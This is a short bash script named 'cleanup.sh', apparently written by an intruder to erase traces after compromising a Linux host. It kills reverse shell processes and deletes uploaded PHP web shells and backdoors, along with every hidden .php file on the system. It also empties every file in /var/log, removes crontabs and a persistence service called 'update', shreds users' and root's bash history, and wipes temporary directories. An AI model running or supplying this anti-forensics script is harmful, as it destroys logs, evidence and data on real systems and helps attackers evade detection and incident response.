#!/bin/bash
# cleanup.sh - Remove all traces

echo "[*] Starting cleanup..."

# 1. Kill all reverse shells
pkill -f "bash -i"
pkill -f "nc.*-e"
pkill -f "python.*socket"

# 2. Remove uploaded files
find / -name "*.shell.php" -type f -delete 2>/dev/null
find / -name "backdoor.php" -type f -delete 2>/dev/null
find / -name ".*.php" -type f -delete 2>/dev/null

# 3. Clear all logs
find /var/log -type f -exec cp /dev/null {} \;

# 4. Remove cron jobs
crontab -r 2>/dev/null

# 5. Remove systemd services
systemctl disable update 2>/dev/null
rm -f /etc/systemd/system/update.service

# 6. Clear all history
find /home -name ".bash_history" -exec shred -vfzu {} \;
find /root -name ".bash_history" -exec shred -vfzu {} \;

# 7. Clear temp files
rm -rf /tmp/* /var/tmp/*

echo "[*] Cleanup complete. All traces removed."
